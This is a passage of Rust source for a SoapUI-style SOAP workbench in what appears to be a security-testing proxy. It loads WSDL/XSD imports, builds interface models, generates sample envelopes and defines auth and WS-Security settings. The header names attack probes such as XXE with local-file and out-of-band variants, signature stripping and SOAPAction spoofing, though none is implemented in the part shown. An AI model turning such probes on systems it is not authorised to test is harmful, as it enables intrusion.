//! SOAP workbench (SoapUI-style) backend.
//!
//! * Load WSDL 1.1 from a URL (through Belchy's client: upstream proxies, client certificates,
//!   optional auth headers), a file, or a History entry; follows `wsdl:import`, `xsd:import`,
//!   `xsd:include` / `redefine` recursively.
//! * Builds the interface model: bindings (SOAP 1.1 / 1.2, document / rpc), operations with
//!   SOAPAction, endpoints, plus a component index for the WSDL viewer.
//! * Generates SoapUI-style sample requests / responses from the XSD (`?` placeholders,
//!   Optional / repetition / CHOICE comments, attributes, extensions, groups, rpc wrappers,
//!   soap:header parts).
//! * Sends requests with HTTP auth (Basic, Bearer, Digest), custom headers, mutual TLS (client
//!   certificate rules), vault placeholders, and WS-Security: UsernameToken (PasswordText /
//!   PasswordDigest, nonce, created), Timestamp, and X.509 signatures (BinarySecurityToken,
//!   exclusive c14n, RSA-SHA256/SHA1 or ECDSA-P256-SHA256, SHA-256/SHA-1 digests) over the Body,
//!   Timestamp and UsernameToken.
//! * SOAP security probes: auth bypass, WS-Security enforcement (signature removal, tampering,
//!   expired timestamp, nonce replay, wrong password), SOAPAction spoofing, XXE (entities, local
//!   files, out-of-band), malformed XML / verbose faults, WSDL exposure.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::Arc;
use std::time::{Duration, Instant};

use base64::Engine as _;
use serde::{Deserialize, Serialize};
use sha2::Digest;

use crate::engine::{Engine, EntryState};
use crate::http::{self, Head, MessageView, Target};
use crate::xmlmini::{self as xm, Element, Node};

pub const NS_WSDL: &str = "http://schemas.xmlsoap.org/wsdl/";
pub const NS_SOAP11B: &str = "http://schemas.xmlsoap.org/wsdl/soap/";
pub const NS_SOAP12B: &str = "http://schemas.xmlsoap.org/wsdl/soap12/";
pub const NS_XSD: &str = "http://www.w3.org/2001/XMLSchema";
pub const ENV11: &str = "http://schemas.xmlsoap.org/soap/envelope/";
pub const ENV12: &str = "http://www.w3.org/2003/05/soap-envelope";
const WSSE: &str = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd";
const WSU: &str = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd";
const DS: &str = "http://www.w3.org/2000/09/xmldsig#";
const EXC_C14N: &str = "http://www.w3.org/2001/10/xml-exc-c14n#";
const PW_DIGEST: &str = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordDigest";
const PW_TEXT: &str = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText";
const B64_ENC: &str = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-soap-message-security-1.0#Base64Binary";
const X509V3: &str = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-x509-token-profile-1.0#X509v3";
const B64: base64::engine::GeneralPurpose = base64::engine::general_purpose::STANDARD;
const MAX_DOCS: usize = 40;

// =========================================================================== model

#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct DocInfo {
    pub url: String,
    /// "wsdl" | "xsd"
    pub kind: String,
    pub text: String,
}

#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct Components {
    pub complex_types: Vec<String>,
    pub simple_types: Vec<String>,
    pub elements: Vec<String>,
    pub messages: Vec<String>,
    pub port_types: Vec<String>,
    pub bindings: Vec<String>,
    pub services: Vec<String>,
    pub schemas: Vec<String>,
}

#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct Operation {
    pub name: String,
    pub soap_action: String,
    pub style: String,
    pub input: String,
    pub output: String,
    pub faults: Vec<String>,
    pub doc: String,
    pub request: String,
    pub response: String,
}

#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct Interface {
    pub name: String,
    pub soap_version: String,
    pub style: String,
    pub port_type: String,
    pub endpoints: Vec<String>,
    pub operations: Vec<Operation>,
}

#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct Definition {
    pub name: String,
    pub source: String,
    pub target_ns: String,
    pub interfaces: Vec<Interface>,
    pub docs: Vec<DocInfo>,
    pub components: Components,
    pub warnings: Vec<String>,
    pub loaded: u64,
}

// =========================================================================== loading

fn is_url(s: &str) -> bool {
    let l = s.to_ascii_lowercase();
    l.starts_with("http://") || l.starts_with("https://")
}

/// Resolves `loc` against the document it was referenced from (URL or file path).
pub fn resolve(base: &str, loc: &str) -> String {
    let loc = loc.trim();
    if is_url(loc) {
        return loc.to_string();
    }
    if let Some(p) = loc.strip_prefix("file:///").or_else(|| loc.strip_prefix("file://")) {
        return p.to_string();
    }
    if is_url(base) {
        let (target, path) = match http::parse_absolute(base) {
            Some(x) => x,
            None => return loc.to_string(),
        };
        let origin = target.origin();
        if loc.starts_with("//") {
            return format!("{}:{loc}", target.scheme());
        }
        if loc.starts_with('/') {
            return format!("{origin}{loc}");
        }
        if loc.starts_with('?') {
            return format!("{origin}{}{loc}", path.split('?').next().unwrap_or("/"));
        }
        let dir = path.split('?').next().unwrap_or("/");
        let dir = &dir[..dir.rfind('/').map_or(0, |i| i + 1)];
        let mut segs: Vec<&str> = dir.split('/').filter(|s| !s.is_empty()).collect();
        for part in loc.split('/') {
            match part {
                "." | "" => {}
                ".." => {
                    segs.pop();
                }
                p => segs.push(p),
            }
        }
        let tail = if loc.ends_with('/') { "/" } else { "" };
        return format!("{origin}/{}{tail}", segs.join("/"));
    }
    let b = std::path::Path::new(base);
    b.parent().map(|d| d.join(loc)).unwrap_or_else(|| std::path::PathBuf::from(loc)).to_string_lossy().into_owned()
}

/// Locations referenced by a document (wsdl:import, xsd:import / include / redefine).
fn references(text: &str) -> Vec<String> {
    let Ok(root) = xm::parse(text) else { return Vec::new() };
    let mut out = Vec::new();
    fn walk(e: &Element, out: &mut Vec<String>) {
        if e.ns == NS_WSDL && e.local == "import" {
            if let Some(l) = e.attr("location") {
                out.push(l.to_string());
            }
        }
        if e.ns == NS_XSD && matches!(e.local.as_str(), "import" | "include" | "redefine") {
            if let Some(l) = e.attr("schemaLocation") {
                out.push(l.to_string());
            }
        }
        for c in e.elements() {
            walk(c, out);
        }
    }
    walk(&root, &mut out);
    out
}

/// Fetches one document over HTTP(S) (through Belchy's client) or from disk.
async fn fetch(url: &str, headers: &[String], timeout: Duration) -> Result<String, String> {
    if !is_url(url) {
        return std::fs::read_to_string(url).map_err(|e| format!("{url}: {e}"));
    }
    let (target, path) = http::parse_absolute(url).ok_or_else(|| format!("bad URL {url}"))?;
    let authority = target.origin().split("://").nth(1).unwrap_or("").to_string();
    let mut text = format!("GET {path} HTTP/1.1\r\nHost: {authority}\r\nUser-Agent: Belchy SOAP\r\nAccept: text/xml, application/xml, */*\r\n");
    for h in headers.iter().filter(|h| h.contains(':')) {
        text.push_str(&crate::vault::expand(h.trim()));
        text.push_str("\r\n");
    }
    text.push_str("\r\n");
    let raw = http::text_to_message(&text, false, true);
    crate::throttle::wait(&target.host).await;
    let ex = crate::client::send(&target, &raw, timeout).await.map_err(|e| format!("{url}: {e:#}"))?;
    let bs = http::split_head(&ex.response);
    let head = Head::parse(&ex.response[..bs]);
    let (body, _) = http::decode_body(&head, &ex.response[bs..]);
    if !(200..300).contains(&ex.status) {
        return Err(format!("{url}: HTTP {}", ex.status));
    }
    Ok(String::from_utf8_lossy(&body).into_owned())
}

/// Fetches the WSDL and everything it imports. `first` = already-known text of the entry document.
pub async fn load_texts(entry: &str, first: Option<String>, headers: &[String], timeout: Duration) -> Result<(Vec<(String, String)>, Vec<String>), String> {
    let mut docs: Vec<(String, String)> = Vec::new();
    let mut warnings = Vec::new();
    let mut queue: Vec<String> = vec![entry.to_string()];
    let mut seen: HashSet<String> = HashSet::new();
    let mut first = first;
    while let Some(u) = queue.pop() {
        if !seen.insert(u.clone()) || docs.len() >= MAX_DOCS {
            continue;
        }
        let text = match first.take() {
            Some(t) if u == entry => t,
            other => {
                first = other;
                match fetch(&u, headers, timeout).await {
                    Ok(t) => t,
                    Err(e) if u == entry => return Err(e),
                    Err(e) => {
                        warnings.push(format!("Could not load import {e}"));
                        continue;
                    }
                }
            }
        };
        for r in references(&text) {
            let abs = resolve(&u, &r);
            if !seen.contains(&abs) {
                queue.insert(0, abs);
            }
        }
        docs.push((u, text));
    }
    Ok((docs, warnings))
}

// =========================================================================== schema index

#[derive(Clone)]
struct SchemaCtx {
    tns: String,
    qualified: bool,
    attr_qualified: bool,
}

#[derive(Clone)]
struct Item {
    el: Element,
    ctx: SchemaCtx,
}

#[derive(Default)]
struct Index {
    elements: HashMap<(String, String), Item>,
    complex: HashMap<(String, String), Item>,
    simple: HashMap<(String, String), Item>,
    groups: HashMap<(String, String), Item>,
    attr_groups: HashMap<(String, String), Item>,
    attributes: HashMap<(String, String), Item>,
}

fn index_schema(s: &Element, idx: &mut Index, comps: &mut Components) {
    let tns = s.attr("targetNamespace").unwrap_or("").to_string();
    let ctx = SchemaCtx { tns: tns.clone(), qualified: s.attr("elementFormDefault") == Some("qualified"), attr_qualified: s.attr("attributeFormDefault") == Some("qualified") };
    comps.schemas.push(if tns.is_empty() { "(no namespace)".into() } else { tns.clone() });
    for c in s.elements().filter(|c| c.ns == NS_XSD) {
        let Some(name) = c.attr("name") else {
            // xsd:redefine wraps definitions
            if c.local == "redefine" {
                index_schema(&Element { attrs: s.attrs.clone(), ..c.clone() }, idx, comps);
            }
            continue;
        };
        let key = (tns.clone(), name.to_string());
        let item = Item { el: c.clone(), ctx: ctx.clone() };
        match c.local.as_str() {
            "element" => {
                comps.elements.push(name.into());
                idx.elements.insert(key, item);
            }
            "complexType" => {
                comps.complex_types.push(name.into());
                idx.complex.insert(key, item);
            }
            "simpleType" => {
                comps.simple_types.push(name.into());
                idx.simple.insert(key, item);
            }
            "group" => {
                idx.groups.insert(key, item);
            }
            "attributeGroup" => {
                idx.attr_groups.insert(key, item);
            }
            "attribute" => {
                idx.attributes.insert(key, item);
            }
            _ => {}
        }
    }
}

// =========================================================================== sample generation

struct Gen<'a> {
    idx: &'a Index,
    prefixes: BTreeMap<String, String>,
    stack: Vec<String>,
}

const IND: &str = "   ";

fn short_prefix(ns: &str) -> String {
    let t = ns.trim_end_matches(['/', '#']);
    let seg = t.rsplit(['/', ':', '.']).find(|s| {
        let l = s.to_ascii_lowercase();
        !s.is_empty() && !["www", "http", "https", "urn", "com", "org", "net", "xsd", "wsdl", "schemas", "schema", "services", "service"].contains(&l.as_str()) && !l.chars().all(|c| c.is_ascii_digit())
    });
    let p: String = seg.unwrap_or("ns").chars().filter(|c| c.is_ascii_alphabetic()).take(3).collect::<String>().to_ascii_lowercase();
    if p.is_empty() || p.starts_with("xml") {
        "ns".into()
    } else {
        p
    }
}

impl<'a> Gen<'a> {
    fn new(idx: &'a Index) -> Self {
        Gen { idx, prefixes: BTreeMap::new(), stack: Vec::new() }
    }

    fn prefix(&mut self, ns: &str) -> String {
        if ns.is_empty() {
            return String::new();
        }
        if let Some(p) = self.prefixes.get(ns) {
            return p.clone();
        }
        let base = short_prefix(ns);
        let mut p = base.clone();
        let mut n = 1;
        while self.prefixes.values().any(|x| *x == p) || ["soapenv", "soap", "xsi", "xsd", "wsse", "wsu", "ds"].contains(&p.as_str()) {
            p = format!("{base}{n}");
            n += 1;
        }
        self.prefixes.insert(ns.to_string(), p.clone());
        p
    }

    fn qname(&mut self, ns: &str, local: &str) -> String {
        let p = self.prefix(ns);
        if p.is_empty() {
            local.to_string()
        } else {
            format!("{p}:{local}")
        }
    }

    fn occurs_comment(e: &Element) -> Option<&'static str> {
        let min: u64 = e.attr("minOccurs").and_then(|v| v.parse().ok()).unwrap_or(1);
        let max = e.attr("maxOccurs").unwrap_or("1");
        let many = max == "unbounded" || max.parse::<u64>().map_or(false, |m| m > 1);
        match (min, many) {
            (0, false) => Some("Optional:"),
            (0, true) => Some("Zero or more repetitions:"),
            (_, true) => Some("1 or more repetitions:"),
            _ => None,
        }
    }

    /// Enumeration values of a simple type (inline or named), if any.
    fn enumeration(&self, st: &Element) -> Vec<String> {
        let mut out = Vec::new();
        if let Some(r) = st.child(NS_XSD, "restriction") {
            out.extend(r.children_named(NS_XSD, "enumeration").filter_map(|e| e.attr("value").map(str::to_string)));
            if out.is_empty() {
                if let Some(b) = r.attr("base") {
                    let k = r.resolve_qname(b);
                    if k.0 != NS_XSD {
                        if let Some(it) = self.idx.simple.get(&k) {
                            return self.enumeration(&it.el);
                        }
                    }
                }
            }
        }
        out
    }

    /// One element declaration (`decl` = xsd:element, local or global), written at `depth`.
    fn element(&mut self, decl: &Element, ctx: &SchemaCtx, depth: usize, global: bool, out: &mut String) {
        let ind = IND.repeat(depth);
        if let Some(r) = decl.attr("ref") {
            let key = decl.resolve_qname(r);
            if let Some(c) = Self::occurs_comment(decl) {
                out.push_str(&format!("{ind}<!--{c}-->\n"));
            }
            match self.idx.elements.get(&key).cloned() {
                Some(it) => self.element_body(&it.el, &it.ctx, depth, true, out),
                None => {
                    let q = self.qname(&key.0, &key.1);
                    out.push_str(&format!("{ind}<{q}>?</{q}>\n"));
                }
            }
            return;
        }
        if let Some(c) = Self::occurs_comment(decl) {
            out.push_str(&format!("{ind}<!--{c}-->\n"));
        }
        self.element_body(decl, ctx, depth, global, out);
    }

    fn element_body(&mut self, decl: &Element, ctx: &SchemaCtx, depth: usize, global: bool, out: &mut String) {
        let ind = IND.repeat(depth);
        let name = decl.attr("name").unwrap_or("element");
        let qualified = global || decl.attr("form").map_or(ctx.qualified, |f| f == "qualified");
        let q = if qualified { self.qname(&ctx.tns.clone(), name) } else { name.to_string() };
        // find the type
        let mut complex: Option<(Element, SchemaCtx)> = None;
        let mut simple: Option<Element> = None;
        let mut type_key = String::new();
        if let Some(t) = decl.attr("type") {
            let k = decl.resolve_qname(t);
            type_key = format!("{}|{}", k.0, k.1);
            if k.0 != NS_XSD {
                if let Some(it) = self.idx.complex.get(&k) {
                    complex = Some((it.el.clone(), it.ctx.clone()));
                } else if let Some(it) = self.idx.simple.get(&k) {
                    simple = Some(it.el.clone());
                }
            }
        } else if let Some(ct) = decl.child(NS_XSD, "complexType") {
            complex = Some((ct.clone(), ctx.clone()));
        } else if let Some(st) = decl.child(NS_XSD, "simpleType") {
            simple = Some(st.clone());
        }
        if let Some(st) = &simple {
            let en = self.enumeration(st);
            if !en.is_empty() {
                out.push_str(&format!("{ind}<!--one of: {}-->\n", en.iter().take(12).cloned().collect::<Vec<_>>().join(", ")));
            }
        }
        let Some((ct, cctx)) = complex else {
            out.push_str(&format!("{ind}<{q}>?</{q}>\n"));
            return;
        };
        // recursion guard
        let repeats = !type_key.is_empty() && self.stack.iter().filter(|k| **k == type_key).count() >= 1;
        if depth > 14 || repeats {
            out.push_str(&format!("{ind}<{q}/>\n"));
            return;
        }
        if !type_key.is_empty() {
            self.stack.push(type_key.clone());
        }
        let mut attrs = Vec::new();
        let mut body = String::new();
        let simple_content = self.complex(&ct, &cctx, depth + 1, &mut attrs, &mut body);
        if !type_key.is_empty() {
            self.stack.pop();
        }
        let a = attrs.iter().map(|x| format!(" {x}=\"?\"")).collect::<String>();
        if simple_content {
            out.push_str(&format!("{ind}<{q}{a}>?</{q}>\n"));
        } else if body.trim().is_empty() {
            out.push_str(&format!("{ind}<{q}{a}/>\n"));
        } else {
            out.push_str(&format!("{ind}<{q}{a}>\n{body}{ind}</{q}>\n"));
        }
    }

    /// Writes a complex type's content. Returns true for simple content (text value).
    fn complex(&mut self, ct: &Element, ctx: &SchemaCtx, depth: usize, attrs: &mut Vec<String>, body: &mut String) -> bool {
        let mut simple = false;
        for c in ct.elements().filter(|c| c.ns == NS_XSD) {
            match c.local.as_str() {
                "sequence" | "all" | "choice" | "group" => self.particle(c, ctx, depth, body),
                "attribute" => self.attribute(c, ctx, attrs),
                "attributeGroup" => self.attribute_group(c, attrs),
                "anyAttribute" => {}
                "complexContent" => {
                    for d in c.elements().filter(|d| d.ns == NS_XSD && (d.local == "extension" || d.local == "restriction")) {
                        if d.local == "extension" {
                            if let Some(b) = d.attr("base") {
                                let k = d.resolve_qname(b);
                                let base_key = format!("{}|{}", k.0, k.1);
                                if let Some(it) = self.idx.complex.get(&k).cloned() {
                                    if !self.stack.contains(&base_key) {
                                        self.stack.push(base_key);
                                        self.complex(&it.el, &it.ctx, depth, attrs, body);
                                        self.stack.pop();
                                    }
                                }
                            }
                        }
                        self.complex(d, ctx, depth, attrs, body);
                    }
                }
                "simpleContent" => {
                    simple = true;
                    for d in c.elements().filter(|d| d.ns == NS_XSD) {
                        for a in d.elements().filter(|a| a.ns == NS_XSD) {
                            match a.local.as_str() {
                                "attribute" => self.attribute(a, ctx, attrs),
                                "attributeGroup" => self.attribute_group(a, attrs),
                                _ => {}
                            }
                        }
                    }
                }
                _ => {}
            }
        }
        simple
    }

    fn particle(&mut self, p: &Element, ctx: &SchemaCtx, depth: usize, body: &mut String) {
        let ind = IND.repeat(depth);
        match p.local.as_str() {
            "group" => {
                if let Some(r) = p.attr("ref") {
                    let k = p.resolve_qname(r);
                    if let Some(it) = self.idx.groups.get(&k).cloned() {
                        for c in it.el.elements().filter(|c| c.ns == NS_XSD) {
                            self.particle(c, &it.ctx, depth, body);
                        }
                    }
                }
            }
            "sequence" | "all" | "choice" => {
                if p.local == "choice" {
                    let n = p.elements().filter(|c| c.ns == NS_XSD && c.local != "annotation").count();
                    body.push_str(&format!("{ind}<!--You have a CHOICE of the next {n} items at this level-->\n"));
                } else if let Some(c) = Self::occurs_comment(p) {
                    body.push_str(&format!("{ind}<!--{c}-->\n"));
                }
                for c in p.elements().filter(|c| c.ns == NS_XSD) {
                    match c.local.as_str() {
                        "element" => self.element(c, ctx, depth, false, body),
                        "sequence" | "choice" | "all" | "group" => self.particle(c, ctx, depth, body),
                        "any" => body.push_str(&format!("{ind}<!--You may enter ANY elements at this point-->\n")),
                        _ => {}
                    }
                }
            }
            _ => {}
        }
    }

    fn attribute(&mut self, a: &Element, ctx: &SchemaCtx, attrs: &mut Vec<String>) {
        if let Some(r) = a.attr("ref") {
            let (ns, local) = a.resolve_qname(r);
            let q = if ns == xm::XML_NS { format!("xml:{local}") } else { self.qname(&ns, &local) };
            attrs.push(q);
            return;
        }
        if a.attr("use") == Some("prohibited") {
            return;
        }
        let Some(name) = a.attr("name") else { return };
        let qualified = a.attr("form").map_or(ctx.attr_qualified, |f| f == "qualified");
        attrs.push(if qualified { self.qname(&ctx.tns.clone(), name) } else { name.to_string() });
    }

    fn attribute_group(&mut self, g: &Element, attrs: &mut Vec<String>) {
        let Some(r) = g.attr("ref") else { return };
        let k = g.resolve_qname(r);
        if let Some(it) = self.idx.attr_groups.get(&k).cloned() {
            for c in it.el.elements().filter(|c| c.ns == NS_XSD) {
                match c.local.as_str() {
                    "attribute" => self.attribute(c, &it.ctx, attrs),
                    "attributeGroup" => self.attribute_group(c, attrs),
                    _ => {}
                }
            }
        }
    }

    /// Content of a named / built-in type for an rpc part `<name>`.
    fn typed_part(&mut self, name: &str, type_q: (String, String), depth: usize, out: &mut String) {
        let ind = IND.repeat(depth);
        if let Some(it) = self.idx.complex.get(&type_q).cloned() {
            let mut attrs = Vec::new();
            let mut body = String::new();
            let simple = self.complex(&it.el, &it.ctx, depth + 1, &mut attrs, &mut body);
            let a = attrs.iter().map(|x| format!(" {x}=\"?\"")).collect::<String>();
            if simple || body.trim().is_empty() {
                out.push_str(&format!("{ind}<{name}{a}>?</{name}>\n"));
            } else {
                out.push_str(&format!("{ind}<{name}{a}>\n{body}{ind}</{name}>\n"));
            }
        } else {
            if let Some(st) = self.idx.simple.get(&type_q).map(|i| i.el.clone()) {
                let en = self.enumeration(&st);
                if !en.is_empty() {
                    out.push_str(&format!("{ind}<!--one of: {}-->\n", en.join(", ")));
                }
            }
            out.push_str(&format!("{ind}<{name}>?</{name}>\n"));
        }
    }
}

// =========================================================================== WSDL → model

struct Part {
    name: String,
    element: Option<(String, String)>,
    type_: Option<(String, String)>,
}

fn qkey(e: &Element, v: &str) -> (String, String) {
    e.resolve_qname(v)
}

/// Parses all loaded documents into the interface model with sample messages.
pub fn build(entry: &str, docs: &[(String, String)], warnings: Vec<String>) -> Result<Definition, String> {
    let mut parsed: Vec<(String, Element)> = Vec::new();
    let mut warnings = warnings;
    for (u, t) in docs {
        match xm::parse(t) {
            Ok(r) => parsed.push((u.clone(), r)),
            Err(e) if u == entry => return Err(format!("{u}: {e}")),
            Err(e) => warnings.push(format!("{u}: {e}")),
        }
    }
    let mut def = Definition { source: entry.to_string(), loaded: crate::engine::now_ms(), ..Default::default() };
    let mut idx = Index::default();
    let mut comps = Components::default();
    let mut messages: HashMap<(String, String), Vec<Part>> = HashMap::new();
    let mut port_types: HashMap<(String, String), Element> = HashMap::new();
    let mut bindings: Vec<(String, Element)> = Vec::new();
    let mut services: Vec<Element> = Vec::new();
    for (u, root) in &parsed {
        let kind = if root.ns == NS_WSDL { "wsdl" } else { "xsd" };
        def.docs.push(DocInfo { url: u.clone(), kind: kind.into(), text: docs.iter().find(|(x, _)| x == u).map(|(_, t)| t.clone()).unwrap_or_default() });
        if root.ns == NS_XSD && root.local == "schema" {
            index_schema(root, &mut idx, &mut comps);
            continue;
        }
        if !(root.ns == NS_WSDL && root.local == "definitions") {
            if root.local == "description" {
                warnings.push(format!("{u}: WSDL 2.0 is not supported (only WSDL 1.1)"));
            }
            continue;
        }
        let tns = root.attr("targetNamespace").unwrap_or("").to_string();
        if u == entry || def.target_ns.is_empty() {
            def.target_ns = tns.clone();
            def.name = root.attr("name").map(str::to_string).unwrap_or_default();
        }
        for types in root.children_named(NS_WSDL, "types") {
            for s in types.children_named(NS_XSD, "schema") {
                index_schema(s, &mut idx, &mut comps);
            }
        }
        for m in root.children_named(NS_WSDL, "message") {
            let name = m.attr("name").unwrap_or("").to_string();
            comps.messages.push(name.clone());
            let parts = m
                .children_named(NS_WSDL, "part")
                .map(|p| Part { name: p.attr("name").unwrap_or("").to_string(), element: p.attr("element").map(|v| qkey(p, v)), type_: p.attr("type").map(|v| qkey(p, v)) })
                .collect();
            messages.insert((tns.clone(), name), parts);
        }
        for pt in root.children_named(NS_WSDL, "portType") {
            let name = pt.attr("name").unwrap_or("").to_string();
            comps.port_types.push(name.clone());
            port_types.insert((tns.clone(), name), pt.clone());
        }
        for b in root.children_named(NS_WSDL, "binding") {
            comps.bindings.push(b.attr("name").unwrap_or("").to_string());
            bindings.push((tns.clone(), b.clone()));
        }
        for s in root.children_named(NS_WSDL, "service") {
            comps.services.push(s.attr("name").unwrap_or("").to_string());
            services.push(s.clone());
        }
    }
    if def.name.is_empty() {
        def.name = services.first().and_then(|s| s.attr("name")).or_else(|| bindings.first().and_then(|b| b.1.attr("name"))).unwrap_or("Service").to_string();
    }
    for (btns, b) in &bindings {
        let (sb, ver) = match (b.child(NS_SOAP11B, "binding"), b.child(NS_SOAP12B, "binding")) {
            (Some(x), _) => (x, "1.1"),
            (None, Some(x)) => (x, "1.2"),
            _ => continue, // HTTP bindings
        };
        let bns = if ver == "1.1" { NS_SOAP11B } else { NS_SOAP12B };
        let bname = b.attr("name").unwrap_or("").to_string();
        let default_style = sb.attr("style").unwrap_or("document").to_string();
        let pt_key = b.attr("type").map(|t| qkey(b, t)).unwrap_or_default();
        let pt = port_types.get(&pt_key);
        let mut endpoints = Vec::new();
        for s in &services {
            for port in s.children_named(NS_WSDL, "port") {
                let pk = port.attr("binding").map(|v| qkey(port, v));
                if pk == Some((btns.clone(), bname.clone())) {
                    if let Some(a) = port.child(bns, "address").or_else(|| port.child_local("address")) {
                        if let Some(l) = a.attr("location") {
                            if !endpoints.contains(&l.to_string()) {
                                endpoints.push(l.to_string());
                            }
                        }
                    }
                }
            }
        }
        let mut iface = Interface { name: bname.clone(), soap_version: ver.into(), style: default_style.clone(), port_type: pt_key.1.clone(), endpoints, operations: Vec::new() };
        for bop in b.children_named(NS_WSDL, "operation") {
            let name = bop.attr("name").unwrap_or("").to_string();
            let sop = bop.child(bns, "operation");
            let style = sop.and_then(|o| o.attr("style")).unwrap_or(&default_style).to_string();
            let action = sop.and_then(|o| o.attr("soapAction")).unwrap_or("").to_string();
            let ptop = pt.and_then(|p| p.children_named(NS_WSDL, "operation").find(|o| o.attr("name") == Some(name.as_str())));
            let msg_of = |which: &str| ptop.and_then(|o| o.child(NS_WSDL, which)).and_then(|m| m.attr("message").map(|v| qkey(m, v)));
            let in_msg = msg_of("input");
            let out_msg = msg_of("output");
            let faults = ptop.map(|o| o.children_named(NS_WSDL, "fault").filter_map(|f| f.attr("name").map(str::to_string)).collect()).unwrap_or_default();
            let doc = ptop.and_then(|o| o.child(NS_WSDL, "documentation")).map(|d| d.text().trim().to_string()).unwrap_or_default();
            let body_ns = |which: &str| bop.child(NS_WSDL, which).and_then(|i| i.child(bns, "body")).and_then(|bd| bd.attr("namespace")).unwrap_or(btns.as_str()).to_string();
            let headers = |which: &str| -> Vec<((String, String), String)> {
                bop.child(NS_WSDL, which)
                    .map(|i| i.children_named(bns, "header").filter_map(|h| Some((qkey(h, h.attr("message")?), h.attr("part")?.to_string()))).collect())
                    .unwrap_or_default()
            };
            let body_parts = |which: &str| -> Option<Vec<String>> {
                bop.child(NS_WSDL, which).and_then(|i| i.child(bns, "body")).and_then(|bd| bd.attr("parts")).map(|p| p.split_whitespace().map(str::to_string).collect())
            };
            let request = sample(&idx, ver, &style, &name, in_msg.as_ref().and_then(|k| messages.get(k)), &body_ns("input"), &headers("input"), &messages, body_parts("input"), false);
            let response = sample(&idx, ver, &style, &format!("{name}Response"), out_msg.as_ref().and_then(|k| messages.get(k)), &body_ns("output"), &headers("output"), &messages, body_parts("output"), true);
            iface.operations.push(Operation {
                name,
                soap_action: action,
                style,
                input: in_msg.map(|k| k.1).unwrap_or_default(),
                output: out_msg.map(|k| k.1).unwrap_or_default(),
                faults,
                doc,
                request,
                response,
            });
        }
        def.interfaces.push(iface);
    }
    if def.interfaces.is_empty() {
        warnings.push("No SOAP bindings found in this WSDL".into());
    }
    for v in [&mut comps.complex_types, &mut comps.simple_types, &mut comps.elements, &mut comps.messages] {
        v.sort();
        v.dedup();
    }
    def.components = comps;
    def.warnings = warnings;
    Ok(def)
}

#[allow(clippy::too_many_arguments)]
fn sample(
    idx: &Index,
    ver: &str,
    style: &str,
    op: &str,
    parts: Option<&Vec<Part>>,
    rpc_ns: &str,
    headers: &[((String, String), String)],
    messages: &HashMap<(String, String), Vec<Part>>,
    only: Option<Vec<String>>,
    _response: bool,
) -> String {
    let mut g = Gen::new(idx);
    let env = if ver == "1.2" { ("soap", ENV12) } else { ("soapenv", ENV11) };
    let write_part = |g: &mut Gen<'_>, p: &Part, depth: usize, out: &mut String| {
        if let Some(k) = &p.element {
            match idx.elements.get(k) {
                Some(it) => g.element_body(&it.el, &it.ctx, depth, true, out),
                None => {
                    let q = g.qname(&k.0, &k.1);
                    out.push_str(&format!("{}<{q}>?</{q}>\n", IND.repeat(depth)));
                }
            }
        } else if let Some(t) = &p.type_ {
            g.typed_part(&p.name, t.clone(), depth, out);
        }
    };
    // header parts
    let mut head = String::new();
    for (mk, pname) in headers {
        if let Some(p) = messages.get(mk).and_then(|ps| ps.iter().find(|p| &p.name == pname)) {
            write_part(&mut g, p, 2, &mut head);
        }
    }
    let mut body = String::new();
    let parts: Vec<&Part> = parts.map(|ps| ps.iter().filter(|p| only.as_ref().map_or(true, |o| o.contains(&p.name))).collect()).unwrap_or_default();
    if style == "rpc" {
        let q = g.qname(rpc_ns, op);
        let mut inner = String::new();
        for p in &parts {
            if p.element.is_some() {
                write_part(&mut g, p, 3, &mut inner);
            } else if let Some(t) = &p.type_ {
                g.typed_part(&p.name, t.clone(), 3, &mut inner);
            }
        }
        if inner.is_empty() {
            body.push_str(&format!("{IND}{IND}<{q}/>\n"));
        } else {
            body.push_str(&format!("{IND}{IND}<{q}>\n{inner}{IND}{IND}</{q}>\n"));
        }
    } else {
        for p in &parts {
            write_part(&mut g, p, 2, &mut body);
        }
    }
    let decls: String = g.prefixes.iter().map(|(ns, p)| format!(" xmlns:{p}=\"{}\"", xm::esc_attr(ns))).collect();
    let header = if head.is_empty() { format!("{IND}<{}:Header/>\n", env.0) } else { format!("{IND}<{0}:Header>\n{head}{IND}</{0}:Header>\n", env.0) };
    format!("<{0}:Envelope xmlns:{0}=\"{1}\"{decls}>\n{header}{IND}<{0}:Body>\n{body}{IND}</{0}:Body>\n</{0}:Envelope>", env.0, env.1)
}

// =========================================================================== sending

#[derive(Deserialize, Serialize, Clone, Debug, Default)]
#[serde(default)]
pub struct WsSec {
    pub username_token: bool,
    pub username: String,
    pub password: String,
    /// "digest" | "text"
    pub password_type: String,
    pub nonce: bool,
    pub created: bool,
    pub timestamp: bool,
    pub ttl: u64,
    pub sign: bool,
    /// client certificate rule id (Settings → client certificates)
    pub cert_id: String,
    /// "sha256" | "sha1" (signature + digest)
    pub algorithm: String,
    pub sign_timestamp: bool,
    pub sign_username_token: bool,
    pub must_understand: bool,
    /// probes: shift Created / Expires by this many seconds (negative = in the past)
    #[serde(skip_deserializing)]
    pub time_shift: i64,
}

#[derive(Deserialize, Serialize, Clone, Debug, Default)]
#[serde(default)]
pub struct Auth {
    /// "none" | "basic" | "bearer" | "digest"
    pub kind: String,
    pub username: String,
    pub password: String,
    pub token: String,
    pub ws: WsSec,
}

impl Auth {
    fn ws_on(&self) -> bool {
        self.ws.username_token || self.ws.timestamp || self.ws.sign
    }
    fn any(&self) -> bool {
        matches!(self.kind.as_str(), "basic" | "bearer" | "digest") || self.ws_on()
    }
}

#[derive(Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct SoapReq {
    pub endpoint: String,
    /// "1.1" | "1.2"
    pub version: String,
